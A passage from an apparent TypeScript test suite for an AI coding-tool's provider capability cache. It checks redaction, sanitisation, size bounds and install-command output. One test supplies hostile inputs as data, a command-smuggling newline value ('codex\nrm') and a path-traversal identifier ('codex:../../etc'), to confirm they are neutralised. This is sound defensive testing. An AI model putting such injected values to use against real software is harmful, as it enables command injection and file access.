            providerInstanceId: "claude-code:work",
            accountFingerprint: "fp-private",
            modelInfos: [{ ...liveModel("claude-opus-5", "Opus 5"), options: [effortOption] }],
          }),
          makeCap("codex", {
            // A runner cannot claim another provider's instance or a malformed driver.
            driverKind: "Evil Driver!",
            providerInstanceId: "claude-code:default",
            modelInfos: [liveModel("gpt-6", "GPT-6")],
          }),
        ],
        disconnectedByScope: {},
      })),
    );
    const rawText = readFileSync(cachePath, "utf8");
    assert.strictEqual(rawText.includes("sk-ant-abcdefghijklmnop"), false);
    assert.strictEqual(rawText.includes("\\u0000"), false);
    assert.strictEqual(rawText.includes("Evil Driver"), false);

    const loaded = cache.load().capabilities;
    const claude = loaded.find((c) => c.provider === "claude-code");
    const codex = loaded.find((c) => c.provider === "codex");
    assert.strictEqual(claude?.driverKind, "claude-code");
    assert.strictEqual(claude?.providerInstanceId, "claude-code:work");
    assert.deepStrictEqual(claude?.modelInfos?.[0]?.options, [
      {
        id: "reasoningEffort",
        label: "Reasoning effort",
        values: [
          { id: "low", label: "Low" },
          { id: "high", label: "High [redacted]" },
        ],
        default: null,
      },
    ]);
    assert.strictEqual(codex?.driverKind, "codex");
    assert.strictEqual(codex?.providerInstanceId, "codex:default");

    // A `schemaVersion: 1` file written before these fields existed loads with defaults.
    const legacyPath = path.join(dir, "legacy.json");
    writeFileSync(
      legacyPath,
      JSON.stringify({
        schemaVersion: 1,
        entries: [
          {
            provider: "antigravity",
            binaryPath: "/usr/local/bin/agy",
            version: "1.6.0",
            minimumVersion: "1.5.1",
            configDir: null,
            modelInfos: [liveModel("gemini-4-pro", "Gemini 4 Pro")],
            updatedAt: "2026-01-01T00:00:00.000Z",
          },
        ],
      }),
      "utf8",
    );
    const legacy = makeFileStudioModelCache(legacyPath).load().capabilities;
    assert.strictEqual(legacy.length, 1);
    assert.strictEqual(legacy[0]?.driverKind, "antigravity");
    assert.strictEqual(legacy[0]?.providerInstanceId, "antigravity:default");
    assert.strictEqual(legacy[0]?.modelInfos?.[0]?.options, undefined);
    assert.deepStrictEqual(legacy[0]?.modelInfos?.[0]?.supportedEfforts, ["low", "medium", "high"]);

    // An oversized option list in a tampered file fails closed instead of reaching the renderer.
    const tamperedPath = path.join(dir, "tampered.json");
    const manyOptions = Array.from({ length: 9 }, (_, index) => ({
      id: `opt${index}`,
      label: `Option ${index}`,
      values: [{ id: "a", label: "A" }],
      default: null,
    }));
    writeFileSync(
      tamperedPath,
      JSON.stringify({
        schemaVersion: 1,
        entries: [
          {
            provider: "codex",
            binaryPath: "/usr/local/bin/codex",
            version: "0.120.0",
            minimumVersion: null,
            configDir: null,
            modelInfos: [{ ...liveModel("gpt-6", "GPT-6"), options: manyOptions }],
            updatedAt: "2026-01-01T00:00:00.000Z",
          },
        ],
      }),
      "utf8",
    );
    assert.deepStrictEqual(makeFileStudioModelCache(tamperedPath).load().capabilities, []);
  });

  it("leaves Codex Persistent out of a catalog an earlier build saved with it", async () => {
    const cache = makeFileStudioModelCache(
      path.join(createTempDir("zeke-cap-cache-"), "studio-model-cache.json"),
    );
    await Effect.runPromise(
      cache.save(() => ({
        capabilities: [
          makeCap("codex", {
            modelInfos: [
              {
                ...liveModel("gpt-6", "GPT-6"),
                options: [codexEffortOption(["ultra", "persistent"])],
              },
            ],
          }),
        ],
        disconnectedByScope: {},
      })),
    );
    assert.deepStrictEqual(cache.load().capabilities[0]?.modelInfos?.[0]?.options, [
      codexEffortOption(["ultra"]),
    ]);
  });

  it.effect(
    "shows and copies a command that replaces Pi's old npm package only when it is outdated",
    () =>
      Effect.gen(function* () {
        const fresh = "npm install -g --ignore-scripts @earendil-works/pi-coding-agent";
        for (const [status, command] of [
          ["not_installed", fresh],
          ["unsupported_version", `npm uninstall -g @mariozechner/pi-coding-agent && ${fresh}`],
        ] as const) {
          const shown = mergeProviderCapabilities([], [makeCap("pi", { status })]);
          assert.strictEqual(shown[0]?.installCommand, command);
          const copied: Array<string> = [];
          const unused = () => Effect.succeed(shown);
          yield* executeStudioProviderAction({
            request: { provider: "pi", action: "copy_install" },
            browser: { open: () => Effect.void },
            clipboard: { writeText: (text) => Effect.sync(() => void copied.push(text)) },
            status,
            disconnectProvider: unused,
            connectProvider: unused,
            recheckProvider: unused,
          });
          assert.deepStrictEqual(copied, [command]);
        }
      }),
  );

  it("bounds runner-reported option descriptors and identity fields when merging capabilities", () => {
    const hugeValues = Array.from({ length: 40 }, (_, index) => ({
      id: `v${index}`,
      label: `Value ${index}\u0007`,
    }));
    const options: ReadonlyArray<RunnerModelOptionDescriptor> = [
      {
        id: "bad id with spaces",
        label: "Dropped",
        values: [{ id: "x", label: "X" }],
        default: null,
      },
      { id: "speed", label: "Speed", values: hugeValues, default: "v3" },
      { id: "empty", label: "Empty", values: [], default: null },
      ...Array.from({ length: 12 }, (_, index) => ({
        id: `extra${index}`,
        label: "x".repeat(500),
        values: [{ id: "on", label: "On" }],
        default: "on",
      })),
    ];
    const merged = mergeProviderCapabilities(
      [],
      [
        makeCap("codex", {
          driverKind: "codex\nrm",
          providerInstanceId: "codex:../../etc",
          modelInfos: [
            // Type-valid but hostile: bad ids, empty and oversized lists, long labels, control characters.
            { ...liveModel("gpt-6", "GPT-6"), options },
          ],
        }),
      ],
    );
    const codex = merged[0];
    assert.strictEqual(codex?.driverKind, "codex");
    assert.strictEqual(codex?.providerInstanceId, "codex:default");
    const bounded = codex?.modelInfos?.[0]?.options ?? [];
    assert.strictEqual(bounded.length, 8);
    assert.strictEqual(bounded[0]?.id, "speed");
    assert.strictEqual(bounded[0]?.values.length, 16);
    assert.strictEqual(bounded[0]?.values[0]?.label, "Value 0");
    assert.strictEqual(bounded[0]?.default, "v3");
    for (const option of bounded) {
      assert.ok(option.label.length <= 80);
    }
  });

  it.effect(
    "projects driverKind, providerInstanceId, and options to the renderer and still strips accountFingerprint",
    () =>
      Effect.gen(function* () {
        const harness = makeStudioHarness({
          adapters: () => [
            {
              ...makeFakeAdapter({ provider: "claude-code" }),
              probeCapability: async () =>
                makeCap("claude-code", {
                  accountFingerprint: "fp-private-hash",
                  models: ["claude-opus-5"],
                  modelInfos: [liveModel("claude-opus-5", "Opus 5")],
                }),
            },
          ],
        });
        yield* Effect.gen(function* () {
          const studio = yield* Studio;
          const caps = yield* studio.getCapabilities(true);
          const claude = caps.find((c) => c.provider === "claude-code");
          assert.strictEqual(claude?.driverKind, "fake");
          assert.strictEqual(claude?.providerInstanceId, "claude-code:default");
          assert.strictEqual(claude?.modelInfos?.[0]?.options?.[0]?.id, "reasoningEffort");
          assert.strictEqual(claude !== undefined && "accountFingerprint" in claude, false);
          assert.strictEqual(JSON.stringify(caps).includes("fp-private-hash"), false);
        }).pipe(Effect.provide(harness.layer));
      }),
  );
});
